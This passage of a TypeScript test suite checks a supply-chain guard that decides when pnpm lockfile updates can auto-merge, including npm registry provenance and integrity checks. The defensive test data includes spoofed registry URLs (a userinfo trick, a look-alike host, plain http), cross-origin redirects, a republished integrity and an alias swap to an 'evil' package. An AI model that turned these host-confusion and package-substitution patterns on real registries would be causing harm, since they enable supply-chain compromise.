      ['foo@1.0.0', 'foo@1.2.3'],
      ['foo@1.0.0', 'foo@01.2.3'],
      /"foo@01.2.3" is a version the parent holds, written another way/,
    ],
    [
      'a key with a peer suffix, which does not split by the grammar',
      ['foo@1.2.3'],
      ['foo@1.2.4(bar@1.0.0)'],
      /"foo@1.2.4\(bar@1.0.0\)" is no registry version/,
    ],
    [
      'a GitHub dependency that moves to another commit',
      [`@honeyglass/utils@https://codeload.github.com/honeyglass/utils/tar.gz/${'1'.repeat(40)}`],
      [`@honeyglass/utils@https://codeload.github.com/honeyglass/utils/tar.gz/${'2'.repeat(40)}`],
      /"@honeyglass\/utils@https:\/\/codeload.github.com\/honeyglass\/utils\/tar.gz\/2{40}" is no registry version/,
    ],
    [
      'a lockfile that moves no version',
      ['foo@1.2.3'],
      ['foo@1.2.3'],
      /"pnpm-lock.yaml" moves no version/,
    ],
  ];
  for (const [name, parent, head, reason] of waits) {
    test(`leaves ${name} to the person`, async () => {
      lockOnly(lockDocument(parent), lockDocument(head));
      await assertLeft(reason);
    });
  }

  test('leaves a version kept with another resolution to the person', async () => {
    const { resolution } = packageOf('foo@1.2.3');
    const tarball = 'https://registry.npmjs.org/foo/-/foo-1.2.3.tgz';
    for (const kept of [
      packageOf('foo@1.2.3', 'other'),
      { resolution: { ...resolution, tarball } },
    ]) {
      const other = stringify({
        lockfileVersion: '9.0',
        settings: { autoInstallPeers: true, excludeLinksFromLockfile: false },
        packages: { 'foo@1.2.3': kept, 'bar@1.0.1': packageOf('bar@1.0.1') },
      });
      lockOnly(lockDocument(['foo@1.2.3', 'bar@1.0.0']), other);
      await assertLeft(/"foo@1.2.3" in "pnpm-lock.yaml" keeps its version with another resolution/);
    }
  });

  test('leaves a lockfile whose text changes but no version or dependency moves to the person', async () => {
    const importers = { '.': { dependencies: { foo: locked('1.2.3', '1.2.3') } } };
    const head = stringify({
      packages: { 'foo@1.2.3': packageOf('foo@1.2.3') },
      importers,
      settings: { autoInstallPeers: true, excludeLinksFromLockfile: false },
      lockfileVersion: '9.0',
    });
    lockOnly(lockDocument(['foo@1.2.3'], importers), `# reordered\n${head}`);
    await assertLeft(/"pnpm-lock.yaml" moves no version/);
  });

  const unsettled: [string, Record<string, unknown>, RegExp][] = [
    ['lockfileVersion', { lockfileVersion: '6.0' }, /no lockfile of the form the supply check/],
    ['settings', { settings: { autoInstallPeers: true } }, /changes its lockfileVersion, settings/],
    [
      'catalogs',
      { catalogs: { default: { zod: locked('4.6.7', '4.6.7') } } },
      /changes its lockfileVersion, settings or catalogs/,
    ],
  ];
  for (const [field, top, reason] of unsettled) {
    test(`leaves a lockfile whose ${field} changes beside its versions to the person`, async () => {
      lockOnly(lockDocument(['foo@1.2.3']), lockDocument(['foo@1.2.4'], {}, top));
      await assertLeft(reason);
    });
  }

  test('leaves a lockfile that is no YAML, or no lockfile, to the person', async () => {
    for (const [head, reason] of [
      ['packages: [', /"pnpm-lock.yaml": YAML with an error/],
      ['packages: {}\nlockfileVersion: 9\n', /no lockfile of the form the supply check allows/],
      ['', /0 YAML documents/],
    ] as const) {
      lockOnly(lockDocument(['foo@1.2.3']), head);
      await assertLeft(reason);
    }
  });

  // pnpm's own document first, as pnpm writes it with packageManager set, then the project's.
  const twoDocuments = (pnpm: string, packages: string[]) =>
    [
      '---',
      lockDocument([`pnpm@${pnpm}`], {
        '.': { packageManagerDependencies: { pnpm: locked(pnpm, pnpm) } },
      }),
      '---',
      lockDocument(packages),
    ].join('\n');

  test('merges a lockfile of two documents, each judged against its own', async () => {
    lockOnly(twoDocuments('12.9.0', ['foo@1.2.3']), twoDocuments('12.9.0', ['foo@1.2.4']));
    await assertMerges('"foo" 1.2.3 → 1.2.4 (patch)');
  });

  test('leaves a major version in the first of two documents to the person', async () => {
    lockOnly(twoDocuments('12.9.0', ['foo@1.2.3']), twoDocuments('13.0.0', ['foo@1.2.4']));
    await assertLeft(/"pnpm" 12.9.0 → 13.0.0 is "version-update:semver-major"/);
  });

  test('leaves a lockfile whose number of documents changes to the person', async () => {
    lockOnly(lockDocument(['foo@1.2.3']), twoDocuments('12.9.0', ['foo@1.2.4']));
    await assertLeft(/holds 2 YAML documents, and 1 at the parent/);
  });

  test('judges each lockfile of a workspace on its own', async () => {
    serve({
      'pnpm-lock.yaml': [lockDocument(['foo@1.2.3']), lockDocument(['foo@1.2.4'])],
      'tools/pnpm-lock.yaml': [lockDocument(['foo@2.0.0']), lockDocument(['foo@2.1.0'])],
    });
    await assertMerges('"foo" 1.2.3 → 1.2.4 (patch), "foo" 2.0.0 → 2.1.0 (minor)');
  });

  test('leaves a major version in a second lockfile to the person', async () => {
    serve({
      'pnpm-lock.yaml': [lockDocument(['foo@1.2.3']), lockDocument(['foo@1.2.4'])],
      'tools/pnpm-lock.yaml': [lockDocument(['foo@1.2.3']), lockDocument(['foo@2.0.0'])],
    });
    await assertLeft(/"foo" 1.2.3 → 2.0.0 is "version-update:semver-major"/);
  });
});

describe('check, the dependencies an importer moves', () => {
  // A lockfile whose root importer resolves foo to `version`, beside the packages it holds.
  const direct = (version: string, packages: string[], specifier = version) =>
    lockDocument(packages, { '.': { dependencies: { foo: locked(specifier, version) } } });

  test('merges a direct minor while another major of the package is held', async () => {
    lockOnly(
      direct('1.0.0', ['foo@1.0.0', 'foo@2.0.0']),
      direct('1.1.0', ['foo@1.1.0', 'foo@2.0.0']),
    );
    await assertMerges('"foo" 1.0.0 → 1.1.0 (minor)');
  });

  test('merges a dependency whose peer suffix alone changes', async () => {
    const lock = (peer: string) =>
      lockDocument([`eslint@${peer}`, 'typescript-eslint@8.71.0'], {
        '.': {
          devDependencies: {
            eslint: locked(peer, peer),
            'typescript-eslint': locked('8.71.0', `8.71.0(eslint@${peer})`),
          },
        },
      });
    lockOnly(lock('10.12.0'), lock('10.13.0'));
    await assertMerges('"eslint" 10.12.0 → 10.13.0 (minor)');
  });

  const waits: [string, string, string, RegExp][] = [
    [
      'a direct major judged from its own version, not from a lower one of that major',
      direct('1.0.0', ['foo@1.0.0', 'foo@2.0.0']),
      direct('2.1.0', ['foo@2.0.0', 'foo@2.1.0']),
      /"foo" 1.0.0 → 2.1.0 is "version-update:semver-major"/,
    ],
    [
      'a direct major to a version the lockfile already holds',
      direct('1.0.0', ['foo@1.0.0', 'foo@2.0.0', 'bar@1.0.0']),
      direct('2.0.0', ['foo@1.0.0', 'foo@2.0.0', 'bar@1.0.1']),
      /"foo" 1.0.0 → 2.0.0 is "version-update:semver-major"/,
    ],
    [
      'a direct move down to a version the lockfile already holds',
      direct('2.0.0', ['foo@1.0.0', 'foo@2.0.0', 'bar@1.0.0']),
      direct('1.0.0', ['foo@1.0.0', 'foo@2.0.0', 'bar@1.0.1']),
      /"foo" 2.0.0 → 1.0.0 moves down in the importer "\." of "pnpm-lock.yaml"/,
    ],
    [
      'a workspace member that moves to a major the lockfile already holds',
      lockDocument(['foo@1.0.0', 'foo@2.0.0', 'bar@1.0.0'], {
        'packages/x': { devDependencies: { foo: locked('*', '1.0.0') } },
      }),
      lockDocument(['foo@1.0.0', 'foo@2.0.0', 'bar@1.0.1'], {
        'packages/x': { devDependencies: { foo: locked('*', '2.0.0') } },
      }),
      /"foo" 1.0.0 → 2.0.0 is "version-update:semver-major"/,
    ],
    [
      'a switch to an npm: alias of another package',
      direct('1.0.0', ['foo@1.0.0', 'bar@2.0.0']),
      direct('bar@2.1.0', ['bar@2.0.0', 'bar@2.1.0'], 'npm:bar@^2.1.0'),
      /"foo" 1.0.0 → bar@2.1.0 is no move between registry versions/,
    ],
    [
      'a switch to a link',
      direct('1.0.0', ['foo@1.0.0', 'bar@1.0.0']),
      direct('link:../foo', ['foo@1.0.0', 'bar@1.0.1'], 'link:../foo'),
      /"foo" 1.0.0 → link:..\/foo is no move between registry versions/,
    ],
    [
      'an importer that starts to use a package the lockfile holds',
      lockDocument(['foo@1.0.0', 'bar@1.0.0']),
      direct('1.0.0', ['foo@1.0.0', 'bar@1.0.1']),
      /the importer "\." of "pnpm-lock.yaml" starts to use "foo"/,
    ],
  ];
  for (const [name, parent, head, reason] of waits) {
    test(`leaves ${name} to the person`, async () => {
      lockOnly(parent, head);
      await assertLeft(reason);
    });
  }
});

describe('check, the dependencies a snapshot moves', () => {
  const STAGED = ['lint-staged@17.6.2', 'listr2@9.0.1', 'string-argv@0.3.2'];

  test('merges a package whose dependencies stay or move a patch', async () => {
    lockOnly(
      snapped(STAGED, { 'lint-staged@17.6.2': { listr2: '9.0.1', 'string-argv': '0.3.2' } }),
      snapped(['lint-staged@17.6.3', 'listr2@9.0.2', 'string-argv@0.3.2'], {
        'lint-staged@17.6.3': { listr2: '9.0.2', 'string-argv': '0.3.2' },
      }),
    );
    await assertMerges('"lint-staged" 17.6.2 → 17.6.3 (patch), "listr2" 9.0.1 → 9.0.2 (patch)');
  });

  test('merges a dependency judged against any snapshot of the version it moves from', async () => {
    lockOnly(
      snapped(['foo@1.0.0', 'bar@1.0.0', 'bar@2.0.0', 'peer@1.0.0', 'peer@2.0.0'], {
        'foo@1.0.0(peer@1.0.0)': { bar: '1.0.0' },
        'foo@1.0.0(peer@2.0.0)': { bar: '2.0.0' },
      }),
      snapped(['foo@1.0.1', 'bar@1.0.0', 'bar@2.0.0', 'peer@1.0.0', 'peer@2.0.0'], {
        'foo@1.0.1(peer@2.0.0)': { bar: '2.0.0' },
      }),
    );
    await assertMerges('"foo" 1.0.0 → 1.0.1 (patch)');
  });

  test('merges a package whose patch moves its dependency a 0.x minor, naming the step', async () => {
    lockOnly(
      snapped(STAGED, { 'lint-staged@17.6.2': { listr2: '9.0.1', 'string-argv': '0.3.2' } }),
      snapped(['lint-staged@17.6.3', 'listr2@9.0.1', 'string-argv@0.4.0'], {
        'lint-staged@17.6.3': { listr2: '9.0.1', 'string-argv': '0.4.0' },
      }),
    );
    await assertMergesLine(
      'each update is a minor or patch version, or a step named beside it lets it through: "lint-staged" 17.6.2 → 17.6.3 (patch), "string-argv" 0.3.2 → 0.4.0 (major, consumer-move, under "lint-staged" 17.6.2 → 17.6.3 (patch))',
    );
  });

  test('merges a package that starts to depend on a version the lockfile holds, naming the step', async () => {
    lockOnly(
      snapped(['follow-redirects@1.15.11', 'debug@4.4.3', 'fast-uri@3.1.0'], {
        'follow-redirects@1.15.11': {},
      }),
      snapped(['follow-redirects@1.15.11', 'debug@4.4.3', 'fast-uri@3.1.9'], {
        'follow-redirects@1.15.11(debug@4.4.3)': { debug: '4.4.3' },
      }),
    );
    await assertMergesLine(
      'each update is a minor or patch version, or a step named beside it lets it through: "fast-uri" 3.1.0 → 3.1.9 (patch), "debug" 4.4.3 (held-version, under "follow-redirects@1.15.11", which stays)',
    );
  });

  const waits: [string, string, string, RegExp][] = [
    [
      'a package that stays and moves its dependency to a major the lockfile holds',
      snapped(['baz@1.0.0', 'foo@1.0.0', 'foo@2.0.0', 'bar@1.0.0'], {
        'baz@1.0.0': { foo: '1.0.0' },
      }),
      snapped(['baz@1.0.0', 'foo@1.0.0', 'foo@2.0.0', 'bar@1.0.1'], {
        'baz@1.0.0': { foo: '2.0.0' },
      }),
      /"foo" 1.0.0 → 2.0.0 is "version-update:semver-major"/,
    ],
    [
      'a package that moves its dependency down',
      snapped(['baz@1.0.0', 'foo@1.0.0', 'foo@1.1.0', 'bar@1.0.0'], {
        'baz@1.0.0': { foo: '1.1.0' },
      }),
      snapped(['baz@1.0.0', 'foo@1.0.0', 'foo@1.1.0', 'bar@1.0.1'], {
        'baz@1.0.0': { foo: '1.0.0' },
      }),
      /"foo" 1.1.0 → 1.0.0 moves down in the snapshot "baz@1.0.0"/,
    ],
    [
      'a package whose dependency turns into an alias',
      snapped(['baz@1.0.0', 'foo@1.0.0', 'evil@1.0.0'], { 'baz@1.0.0': { foo: '1.0.0' } }),
      snapped(['baz@1.0.1', 'foo@1.0.0', 'evil@1.0.0'], { 'baz@1.0.1': { foo: 'evil@1.0.0' } }),
      /"foo" 1.0.0 → evil@1.0.0 is no move between registry versions/,
    ],
    [
      'a lockfile whose one change is a package that starts to depend on a version it holds',
      snapped(['follow-redirects@1.15.11', 'debug@4.4.3'], { 'follow-redirects@1.15.11': {} }),
      snapped(['follow-redirects@1.15.11', 'debug@4.4.3'], {
        'follow-redirects@1.15.11(debug@4.4.3)': { debug: '4.4.3' },
      }),
      /"pnpm-lock.yaml" moves no version/,
    ],
  ];
  for (const [name, parent, head, reason] of waits) {
    test(`leaves ${name} to the person`, async () => {
      lockOnly(parent, head);
      await assertLeft(reason);
    });
  }
});

// What the fake registry serves, in the registry's shape: a name's packument and the attestations
// of a version with provenance. Each integrity is the one the lockfile fixtures record for the key.
const DAY_MS = 86_400_000;
const SLSA = 'https://slsa.dev/provenance/v1';
const PUBLISH = 'https://github.com/npm/attestation/tree/main/specs/publish/v0.1';

// The packument of a name: its maintainers, and each version published the given days before now
// by its publisher, `PUBLISHER` unless named, whose entry marks attestations when it has a source
// repository.
const packumentOf = (
  name: string,
  maintainers: string[],
  versions: Record<string, [days: number, repository: string | null, publisher?: string]>,
) => {
  const listed = Object.entries(versions);
  const time: Record<string, string> = {
    created: '2020-01-01T00:00:00.000Z',
    ...Object.fromEntries(
      listed.map(([version, [days]]) => [
        version,
        new Date(Date.now() - days * DAY_MS).toISOString(),
      ]),
    ),
  };
  return {
    _id: name,
    name,
    maintainers: maintainers.map(account => ({ name: account, email: `${account}@example.com` })),
    time,
    versions: Object.fromEntries(
      listed.map(([version, [, repository, publisher = PUBLISHER]]) => [
        version,
        {
          name,
          version,
          _npmUser: { name: publisher, email: `${publisher}@example.com` },
          dist: {
            integrity: packageOf(`${name}@${version}`).resolution.integrity,
            ...(repository === null
              ? {}
              : {
                  attestations: { url: 'https://example.com', provenance: { predicateType: SLSA } },
                }),
          },
        },
      ]),
    ),
  };
};

// The SLSA provenance statement of a version: its subject, the version with the sha512 of its
// lockfile integrity in hex, and the repository its workflow ran in.
const statementOf = (
  name: string,
  version: string,
  repository: string,
  subject = `pkg:npm/${name}@${version}`,
) => ({
  _type: 'https://in-toto.io/Statement/v1',
  subject: [
    {
      name: subject,
      digest: { sha512: createHash('sha512').update(`${name}@${version}`).digest('hex') },
    },
  ],
  predicateType: SLSA,
  predicate: {
    buildDefinition: {
      buildType: 'https://slsa-framework.github.io/github-actions-buildtypes/workflow/v1',
      externalParameters: {
        workflow: { ref: 'refs/heads/main', repository, path: '.github/workflows/release.yml' },
      },
    },
  },
});

// A statement in its DSSE envelope, as the registry lists each attestation.
const envelopeOf = (
  predicateType: string,
  statement: unknown,
  payloadType = 'application/vnd.in-toto+json',
) => ({
  predicateType,
  bundle: {
    mediaType: 'application/vnd.dev.sigstore.bundle.v0.3+json',
    dsseEnvelope: {
      payload: Buffer.from(JSON.stringify(statement)).toString('base64'),
      payloadType,
      signatures: [{ sig: 'c2lnbmF0dXJl', keyid: '' }],
    },
  },
});

// The attestations of a version: npm's publish attestation, then each statement given.
const attestationsOf = (...statements: unknown[]) => ({
  attestations: [
    envelopeOf(PUBLISH, { _type: 'https://in-toto.io/Statement/v0.1', predicateType: PUBLISH }),
    ...statements.map(statement => envelopeOf(SLSA, statement)),
  ],
});

// The fake registry serves the name's packument and, for each version with a source repository,
// its attestations, whose subject is `subject` when given.
const publish = (
  name: string,
  maintainers: string[],
  versions: Record<string, [days: number, repository: string | null, publisher?: string]>,
  subject?: string,
) => {
  const path = name.replace('/', '%2f');
  registryAnswers.set(`GET /${path}`, {
    status: 200,
    body: packumentOf(name, maintainers, versions),
  });
  for (const [version, [, repository]] of Object.entries(versions))
    if (repository !== null)
      registryAnswers.set(`GET /-/npm/v1/attestations/${path}@${version}`, {
        status: 200,
        body: attestationsOf(statementOf(name, version, repository, subject)),
      });
};

describe('check, the npm registry', () => {
  // astro moves a minor and starts to depend on tinyps, a name new to the lockfile.
  const ASTRO_BEFORE = snapped(['astro@7.3.8'], { 'astro@7.3.8': {} });
  const ASTRO_AFTER = snapped(['astro@7.4.5', 'tinyps@0.5.1'], {
    'astro@7.4.5': { tinyps: '0.5.1' },
    'tinyps@0.5.1': {},
  });
  const ASTRO = 'https://github.com/withastro/astro';
  const TINYPS = 'https://github.com/tinylibs/tinyps';
  const TINYPS_LINE =
    'each update is a minor or patch version, or a step named beside it lets it through: "astro" 7.3.8 → 7.4.5 (minor), "tinyps" 0.5.1 (release-age, 18 days public, under "astro" 7.3.8 → 7.4.5 (minor))';
  const TINYPS_PACKUMENT = 'GET /tinyps';
  const TINYPS_ATTESTATIONS = 'GET /-/npm/v1/attestations/tinyps@0.5.1';
  // tinyps 18.1 days public, of maintainers astro does not list, and astro, both with provenance.
  const publishAstro = (tinyps: string | null = TINYPS) => {
    lockOnly(ASTRO_BEFORE, ASTRO_AFTER);
    publish('tinyps', ['tinylibs-a'], { '0.5.1': [18.1, tinyps] });
    publish('astro', ['astro-a', 'astro-b'], { '7.3.8': [40, null], '7.4.5': [1, ASTRO] });
  };
  const keys = () => registryRequests.map(({ key }) => key);

  test('merges a new name 14 days public, each packument and attestation read in order without a token', async () => {
    publishAstro();
    await assertMergesLine(TINYPS_LINE);
    assert.deepEqual(
      registryRequests.map(({ key, authorization, cookie, accept }) => [
        key,
        authorization,
        cookie,
        accept,
      ]),
      [
        [TINYPS_PACKUMENT, undefined, undefined, 'application/json'],
        [TINYPS_ATTESTATIONS, undefined, undefined, 'application/json'],
        ['GET /astro', undefined, undefined, 'application/json'],
        ['GET /-/npm/v1/attestations/astro@7.4.5', undefined, undefined, 'application/json'],
      ],
    );
    assert.ok(requests.every(({ authorization }) => authorization === 'Bearer test-token'));
  });

  test("merges a new name of its consumer's maintainers and source, its repository as owner/name in lower case", async () => {
    const BINDING = '@rolldown/binding-wasm32-wasi';
    lockOnly(
      snapped(['rolldown@1.2.15'], { 'rolldown@1.2.15': {} }),
      snapped(['rolldown@1.3.1', `${BINDING}@1.3.1`], {
        'rolldown@1.3.1': { [BINDING]: '1.3.1' },
        [`${BINDING}@1.3.1`]: {},
      }),
    );
    publish('rolldown', ['rolldown-a', 'rolldown-b', 'rolldown-c'], {
      '1.2.15': [20, null],
      '1.3.1': [3, 'https://github.com/rolldown/rolldown'],
    });
    publish(
      BINDING,
      ['rolldown-a', 'rolldown-b'],
      { '1.3.1': [3, 'https://github.com/Rolldown/Rolldown.git'] },
      'pkg:npm/%40rolldown/binding-wasm32-wasi@1.3.1',
    );
    await assertMergesLine(
      'each update is a minor or patch version, or a step named beside it lets it through: "rolldown" 1.2.15 → 1.3.1 (minor), "@rolldown/binding-wasm32-wasi" 1.3.1 (same-maintainers, rolldown/rolldown, under "rolldown" 1.2.15 → 1.3.1 (minor))',
    );
    assert.deepEqual(keys(), [
      'GET /@rolldown%2fbinding-wasm32-wasi',
      'GET /-/npm/v1/attestations/@rolldown%2fbinding-wasm32-wasi@1.3.1',
      'GET /rolldown',
      'GET /-/npm/v1/attestations/rolldown@1.3.1',
    ]);
  });

  describe('a new name whose entry marks no attestations', () => {
    // rolldown 1.2.15 → 1.3.1, with provenance, starts to depend on its new binding, whose entry
    // marks no attestations, three days public; the registry answers `attestations` for the
    // binding's, else 404.
    const BINDING = '@rolldown/binding-wasm32-wasi';
    const BINDING_ATTESTATIONS = 'GET /-/npm/v1/attestations/@rolldown%2fbinding-wasm32-wasi@1.3.1';
    const SUBJECT = 'pkg:npm/%40rolldown/binding-wasm32-wasi@1.3.1';
    const unmarked = (attestations?: Answer) => {
      lockOnly(
        snapped(['rolldown@1.2.15'], { 'rolldown@1.2.15': {} }),
        snapped(['rolldown@1.3.1', `${BINDING}@1.3.1`], {
          'rolldown@1.3.1': { [BINDING]: '1.3.1' },
          [`${BINDING}@1.3.1`]: {},
        }),
      );
      publish('rolldown', ['rolldown-a', 'rolldown-b'], {
        '1.2.15': [20, null],
        '1.3.1': [3, 'https://github.com/rolldown/rolldown'],
      });
      publish(BINDING, ['rolldown-a'], { '1.3.1': [3, null] });
      if (attestations !== undefined) registryAnswers.set(BINDING_ATTESTATIONS, attestations);
    };
    const statementFrom = (repository: string) =>
      attestationsOf(statementOf(BINDING, '1.3.1', repository, SUBJECT));

    test("leaves it to the release age without provenance where its consumer's version has it", async () => {
      unmarked();
      await assertLeft(
        /^no merge, left to the person: "rolldown@1\.3\.1" starts to depend on "@rolldown\/binding-wasm32-wasi" 1\.3\.1 in "pnpm-lock\.yaml", a new name without provenance where its consumer's version has it, public for 3 days; it merges from 14 days on, with a later pull request\n$/,
      );
      assert.deepEqual(keys(), [
        'GET /@rolldown%2fbinding-wasm32-wasi',
        BINDING_ATTESTATIONS,
        'GET /rolldown',
        'GET /-/npm/v1/attestations/rolldown@1.3.1',
      ]);
    });

    test('reads attestations without a provenance statement as no provenance', async () => {
      unmarked({ status: 200, body: attestationsOf() });
      await assertLeft(/a new name without provenance where its consumer's version has it/);
    });

    test("merges it when its attestations name its consumer's source repository", async () => {
      unmarked({ status: 200, body: statementFrom('https://github.com/rolldown/rolldown') });
      await assertMergesLine(
        'each update is a minor or patch version, or a step named beside it lets it through: "rolldown" 1.2.15 → 1.3.1 (minor), "@rolldown/binding-wasm32-wasi" 1.3.1 (same-maintainers, rolldown/rolldown, under "rolldown" 1.2.15 → 1.3.1 (minor))',
      );
    });

    test('leaves it to the release age when its attestations name another source repository', async () => {
      unmarked({ status: 200, body: statementFrom('https://github.com/rolldown/other') });
      await assertLeft(
        /a new name of its consumer's maintainers from another source repository, rolldown\/other, public for 3 days/,
      );
    });

    const refused: [string, Answer, string, RegExp][] = [
      [
        'a 5xx',
        { status: 502, raw: 'Bad Gateway' },
        'retry',
        /the registry answered 502 to GET http:\/\/127\.0\.0\.1:\d+\/-\/npm\/v1\/attestations\/@rolldown%2fbinding-wasm32-wasi@1\.3\.1/,
      ],
      ['another status', { status: 403, raw: 'Forbidden' }, 'ask', /the registry answered 403/],
      [
        'a redirect',
        { status: 302, location: 'https://example.com/attestations', raw: '' },
        'ask',
        /the registry answered 302/,
      ],
      [
        'a statement of another version',
        {
          status: 200,
          body: attestationsOf(
            statementOf(
              BINDING,
              '1.3.1',
              'https://github.com/rolldown/rolldown',
              'pkg:npm/%40rolldown/binding-wasm32-wasi@1.3.0',
            ),
          ),
        },
        'ask',
        /answered a statement whose subject is not pkg:npm\/%40rolldown\/binding-wasm32-wasi@1\.3\.1/,
      ],
      [
        'two provenance statements',
        {
          status: 200,
          body: attestationsOf(
            ...[1, 2].map(() =>
              statementOf(BINDING, '1.3.1', 'https://github.com/rolldown/rolldown', SUBJECT),
            ),
          ),
        },
        'ask',
        /answered 2 SLSA provenance statements/,
      ],
    ];
    for (const [name, answer, kind, reason] of refused) {
      test(`refuses ${name} for its attestations, kind ${kind}`, async () => {
        unmarked(answer);
        await assertRefused(kind, reason);
      });
    }
  });

  // The registry knows neither name, or only the consumer: the name is left out, and the pull
  // request waits with no refusal.
  const unknown: [string, () => void, string[]][] = [
    ['neither name', () => {}, [TINYPS_PACKUMENT, 'GET /astro']],
    [
      'the new name',
      () => publish('astro', ['astro-a'], { '7.3.8': [40, null], '7.4.5': [1, ASTRO] }),
      [TINYPS_PACKUMENT, 'GET /astro', 'GET /-/npm/v1/attestations/astro@7.4.5'],
    ],
  ];
  for (const [name, arrange, read] of unknown) {
    test(`leaves a new name to the person when the registry does not know ${name}`, async () => {
      lockOnly(ASTRO_BEFORE, ASTRO_AFTER);
      arrange();
      await assertLeft(
        /^no merge, left to the person: "astro@7.4.5" starts to depend on "tinyps" 0.5.1 in "pnpm-lock.yaml", a new name the check holds no registry facts of\n$/,
      );
      assert.deepEqual(keys(), read);
    });
  }

  test('leaves a new name whose version its packument lacks to the person', async () => {
    publishAstro();
    publish('tinyps', ['tinylibs-a'], { '0.5.0': [30, null] });
    await assertLeft(
      /"tinyps" 0.5.1 in "pnpm-lock.yaml", a new name whose version the registry does not serve\n$/,
    );
  });

  test('leaves a new name the registry serves with another integrity to the person', async () => {
    publishAstro(null);
    const packument = packumentOf('tinyps', ['tinylibs-a'], { '0.5.1': [18.1, null] });
    const entry = packument.versions['0.5.1'];
    assert.ok(entry);
    entry.dist.integrity = packageOf('tinyps@0.5.1', 'republished').resolution.integrity;
    registryAnswers.set(TINYPS_PACKUMENT, { status: 200, body: packument });
    await assertLeft(
      /a new name the registry serves with another integrity than the lockfile's\n$/,
    );
  });

  test('reads nothing from the registry for a pull request the first pass leaves to the person', async () => {
    const lock = (
      three: string,
      packages: string[],
      snapshots: Record<string, Record<string, string>>,
    ) =>
      snapped([`three@${three}`, ...packages], snapshots, {
        '.': { dependencies: { three: locked(three, three) } },
      });
    publishAstro();
    lockOnly(
      lock('0.128.0', ['astro@7.3.8'], { 'astro@7.3.8': {} }),
      lock('0.187.0', ['astro@7.4.5', 'tinyps@0.5.1'], {
        'astro@7.4.5': { tinyps: '0.5.1' },
        'tinyps@0.5.1': {},
      }),
    );
    await assertLeft(/"three" 0.128.0 → 0.187.0 is "version-update:semver-major"/);
    assert.deepEqual(registryRequests, []);
  });

  test('looks at no npm_config_registry for a pull request the first pass leaves to the person', async () => {
    const direct = (version: string) =>
      lockDocument([`three@${version}`], {
        '.': { dependencies: { three: locked(version, version) } },
      });
    lockOnly(direct('0.128.0'), direct('0.187.0'));
    answers.set(COMMITS, { status: 200, body: [commit()] });
    const result = await run(['check'], {
      GITHUB_EVENT_PATH: eventFile(),
      npm_config_registry: 'https://example.com',
    });
    assert.equal(result.status, 0, result.stderr);
    assert.equal(result.output, 'merge=false\n');
    assert.deepEqual(registryRequests, []);
  });

  // The check on the pull request, asserted to refuse with the kind, writing no merge line.
  const assertRefused = async (
    kind: string,
    reason: RegExp,
    env: Record<string, string | undefined> = {},
  ) => {
    answers.set(COMMITS, { status: 200, body: [commit()] });
    const result = await run(['check'], { GITHUB_EVENT_PATH: eventFile(), ...env });
    assert.equal(result.status, 2, result.stdout);
    assert.equal(result.output, '');
    assert.deepEqual(refusalOf(result.stderr), { kind, step: STEP });
    assert.match(result.stderr, reason);
    return result.stderr;
  };

  // npm's registry as npm writes it and without the slash, and unset: each passes the check of
  // the registry, so the bound on the reads, which comes after it, refuses 51 before a request. A
  // change that sent one would reach the closed proxy of `run`, never registry.npmjs.org.
  for (const value of ['https://registry.npmjs.org', 'https://registry.npmjs.org/', undefined]) {
    test(`takes npm_config_registry ${value ?? 'unset'} as registry.npmjs.org`, async () => {
      hub(50);
      await assertRefused('ask', /the pull request adds more new names than the check reads/, {
        npm_config_registry: value,
      });
      assert.deepEqual(registryRequests, []);
    });
  }

  test('reads a registry on this machine named with a trailing slash at the same paths', async () => {
    publishAstro();
    answers.set(COMMITS, { status: 200, body: [commit()] });
    answers.set(RULES, { status: 200, body: REQUIRED_CHECKS });
    const result = await run(['check'], {
      GITHUB_EVENT_PATH: eventFile(),
      npm_config_registry: `${registryUrl}/`,
    });
    assert.equal(result.status, 0, result.stderr);
    assert.equal(result.stdout, `merge once the required checks pass: ${TINYPS_LINE}\n`);
    assert.deepEqual(keys(), [
      TINYPS_PACKUMENT,
      TINYPS_ATTESTATIONS,
      'GET /astro',
      'GET /-/npm/v1/attestations/astro@7.4.5',
    ]);
  });

  const elsewhere: [string, () => string][] = [
    ['a mirror', () => 'https://registry.npmmirror.com'],
    ['npm over http', () => 'http://registry.npmjs.org'],
    ["a host below npm's name", () => 'https://registry.npmjs.org.example.com'],
    ['a user part before another host', () => 'https://registry.npmjs.org@127.0.0.1:1'],
    ['two trailing slashes', () => 'https://registry.npmjs.org//'],
    ['this machine by another name', () => registryUrl.replace('127.0.0.1', 'localhost')],
  ];
  for (const [name, url] of elsewhere) {
    test(`refuses ${name} as the registry, before any request`, async () => {
      publishAstro();
      await assertRefused('ask', /npm_config_registry is "/, { npm_config_registry: url() });
      assert.deepEqual(registryRequests, []);
    });
  }

  test('asks for a re-run when the registry cannot be reached', async () => {
    publishAstro();
    await assertRefused('retry', /did not reach the registry or got no answer within 30 s/, {
      npm_config_registry: closedUrl,
    });
  });

  // A redirect within the registry, and one to a server of another origin that would serve the
  // packument: neither is followed.
  for (const other of [false, true]) {
    test(`refuses a redirect ${other ? 'to another origin' : 'within the registry'}, and follows it nowhere`, async t => {
      const elsewhereRequests: Request[] = [];
      const elsewhere = fakeOf(
        new Map([
          [
            'GET /tinyps',
            { status: 200, body: packumentOf('tinyps', ['tinylibs-a'], { '0.5.1': [18.1, null] }) },
          ],
        ]),
        elsewhereRequests,
      );
      await new Promise<void>(resolve => elsewhere.listen(0, '127.0.0.1', resolve));
      // Closed also when an assertion fails, so no open server holds the test run.
      t.after(() => {
        elsewhere.closeAllConnections();
        elsewhere.close();
      });
      publishAstro();
      const location = other ? `${urlOf(elsewhere)}/tinyps` : `${registryUrl}/elsewhere`;
      registryAnswers.set(TINYPS_PACKUMENT, { status: 302, location });
      await assertRefused(
        'ask',
        /the registry answered 302 to GET http:\/\/127\.0\.0\.1:\d+\/tinyps/,
      );
      assert.deepEqual(keys(), [TINYPS_PACKUMENT]);
      assert.deepEqual(elsewhereRequests, []);
    });
  }

  // The tinyps packument with one change, served in place of the one publishAstro serves.
  const servedPackument = (change: (served: ReturnType<typeof packumentOf>) => void) => () => {
    const served = packumentOf('tinyps', ['tinylibs-a'], { '0.5.1': [18.1, TINYPS] });
    change(served);
    registryAnswers.set(TINYPS_PACKUMENT, { status: 200, body: served });
  };
  // The tinyps attestations, served in place of the ones publishAstro serves.
  const servedAttestations = (body: unknown) => () =>
    registryAnswers.set(TINYPS_ATTESTATIONS, { status: 200, body });
  const statement = statementOf('tinyps', '0.5.1', TINYPS);
  const failed: [string, () => void, string, RegExp][] = [
    [
      'a 5xx',
      () => registryAnswers.set(TINYPS_PACKUMENT, { status: 502, raw: 'Bad Gateway' }),
      'retry',
